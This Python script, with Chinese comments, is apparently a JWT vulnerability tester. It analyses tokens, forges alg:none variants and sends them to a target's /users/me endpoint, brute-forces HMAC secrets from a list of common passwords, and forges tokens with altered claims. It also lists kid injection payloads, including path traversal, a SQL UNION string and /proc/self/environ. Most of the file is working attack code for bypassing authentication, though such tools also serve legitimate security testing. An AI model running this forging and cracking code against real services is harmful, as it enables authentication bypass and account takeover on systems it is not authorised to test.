#!/usr/bin/env python3
"""测试 JSON Web Token 漏洞的 Agent。

测试 JWT 实现是否存在算法混淆、none 算法绕过、弱 HMAC 密钥、
kid 注入、缺少声明以及 Token 伪造等问题，以检测认证绕过风险。
"""

import json
import base64
import hmac
import hashlib
import sys
from pathlib import Path
from datetime import datetime

try:
    import requests
except ImportError:
    requests = None


COMMON_SECRETS = [
    "secret", "password", "123456", "jwt_secret", "supersecret",
    "key", "changeme", "default", "your-256-bit-secret",
    "my-secret-key", "jwt-secret", "s3cr3t", "secret123",
    "apisecret", "qwerty", "letmein", "1234567890",
]


class JWTTestAgent:
    """测试 JWT 实现的安全漏洞。"""

    def __init__(self, base_url=None, output_dir="./jwt_test"):
        self.base_url = base_url.rstrip("/") if base_url else None
        self.output_dir = Path(output_dir)
        self.output_dir.mkdir(parents=True, exist_ok=True)
        self.findings = []

    def decode_jwt(self, token):
        """在不验证的情况下解码 JWT 头部和 Payload。"""
        parts = token.split(".")
        if len(parts) != 3:
            return None, None, None
        def pad(s):
            return s + "=" * (4 - len(s) % 4)
        try:
            header = json.loads(base64.urlsafe_b64decode(pad(parts[0])))
            payload = json.loads(base64.urlsafe_b64decode(pad(parts[1])))
            return header, payload, parts[2]
        except Exception:
            return None, None, None

    def analyze_token(self, token):
        """分析 JWT 是否存在安全问题。"""
        header, payload, sig = self.decode_jwt(token)
        if not header:
            return {"error": "Invalid JWT"}

        issues = []
        alg = header.get("alg", "")
        if alg == "none":
            issues.append({"severity": "critical", "issue": "alg 设置为 'none'"})
        if alg in ("HS256", "HS384", "HS512"):
            issues.append({"severity": "info", "issue": f"对称算法 {alg} - 测试弱密钥"})
        if "kid" in header:
            issues.append({"severity": "info", "issue": f"存在 kid：{header['kid']} - 测试注入"})
        if "jku" in header:
            issues.append({"severity": "medium", "issue": f"存在 jku：{header['jku']} - 测试 JWKS 欺骗"})
        if "exp" not in payload:
            issues.append({"severity": "high", "issue": "缺少过期声明"})
        if "iss" not in payload:
            issues.append({"severity": "medium", "issue": "缺少发行者声明"})
        if "aud" not in payload:
            issues.append({"severity": "medium", "issue": "缺少受众声明"})

        for i in issues:
            self.findings.append({"severity": i["severity"], "type": "JWT Analysis", "detail": i["issue"]})

        return {"header": header, "payload": payload, "issues": issues}

    def test_none_algorithm(self, token):
        """伪造 alg:none 的 Token 以绕过签名。"""
        header, payload, _ = self.decode_jwt(token)
        if not header:
            return []

        header["alg"] = "none"
        new_header = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip("=")
        parts = token.split(".")
        variants = [
            f"{new_header}.{parts[1]}.",
            f"{new_header}.{parts[1]}.{parts[2]}",
            f"{new_header}.{parts[1]}.e30",
        ]

        results = []
        if self.base_url and requests:
            for v in variants:
                resp = requests.get(f"{self.base_url}/users/me",
                                    headers={"Authorization": f"Bearer {v}"}, timeout=10)
                if resp.status_code == 200:
                    results.append({"variant": v[:60], "accepted": True})
                    self.findings.append({
                        "severity": "critical",
                        "type": "alg:none Bypass",
                        "detail": "服务器接受 alg:none 的 JWT",
                    })
        return variants

    def brute_force_secret(self, token):
        """使用常见密码暴力破解 HMAC 密钥。"""
        header, _, _ = self.decode_jwt(token)
        if not header or header.get("alg") not in ("HS256", "HS384", "HS512"):
            return None

        parts = token.split(".")
        signing_input = f"{parts[0]}.{parts[1]}".encode()
        signature = parts[2]

        alg_map = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
        h = alg_map[header["alg"]]

        for secret in COMMON_SECRETS:
            expected = base64.urlsafe_b64encode(
                hmac.new(secret.encode(), signing_input, h).digest()
            ).decode().rstrip("=")
            if expected == signature:
                self.findings.append({
                    "severity": "critical",
                    "type": "Weak JWT Secret",
                    "detail": f"找到密钥：'{secret}'",
                })
                return secret
        return None

    def forge_token(self, token, claims_override, secret=None):
        """伪造修改了声明的 JWT。"""
        header, payload, _ = self.decode_jwt(token)
        if not header:
            return None
        payload.update(claims_override)
        h_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip("=")
        p_b64 = base64.urlsafe_b64encode(json.dumps(payload).encode()).decode().rstrip("=")
        signing_input = f"{h_b64}.{p_b64}".encode()

        if secret and header.get("alg") in ("HS256", "HS384", "HS512"):
            alg_map = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
            sig = base64.urlsafe_b64encode(
                hmac.new(secret.encode(), signing_input, alg_map[header["alg"]]).digest()
            ).decode().rstrip("=")
            return f"{h_b64}.{p_b64}.{sig}"
        return f"{h_b64}.{p_b64}."

    def test_kid_injection(self, token):
        """测试 kid 头部参数是否存在注入。"""
        header, payload, _ = self.decode_jwt(token)
        if not header or "kid" not in header:
            return []

        payloads = [
            "../../dev/null",
            "' UNION SELECT 'secret' --",
            "/proc/self/environ",
        ]
        results = []
        for p in payloads:
            results.append({"kid_payload": p, "test": "需要手动验证"})
        self.findings.append({
            "severity": "medium",
            "type": "kid Injection Candidates",
            "detail": f"存在 kid 参数 - 测试 {len(payloads)} 个注入 Payload",
        })
        return results

    def generate_report(self, token=None):
        analysis = None
        secret = None
        if token:
            analysis = self.analyze_token(token)
            secret = self.brute_force_secret(token)
            self.test_none_algorithm(token)
            self.test_kid_injection(token)

        report = {
            "report_date": datetime.utcnow().isoformat(),
            "base_url": self.base_url,
            "jwt_analysis": analysis,
            "secret_found": secret,
            "findings": self.findings,
            "total_findings": len(self.findings),
        }
        out = self.output_dir / "jwt_test_report.json"
        with open(out, "w") as f:
            json.dump(report, f, indent=2)
        print(json.dumps(report, indent=2))
        return report


def main():
    if len(sys.argv) < 2:
        print("用法：agent.py <jwt_token> [--url <base_url>]")
        sys.exit(1)
    token = sys.argv[1]
    url = None
    if "--url" in sys.argv:
        url = sys.argv[sys.argv.index("--url") + 1]
    agent = JWTTestAgent(url)
    agent.generate_report(token)


if __name__ == "__main__":
    main()
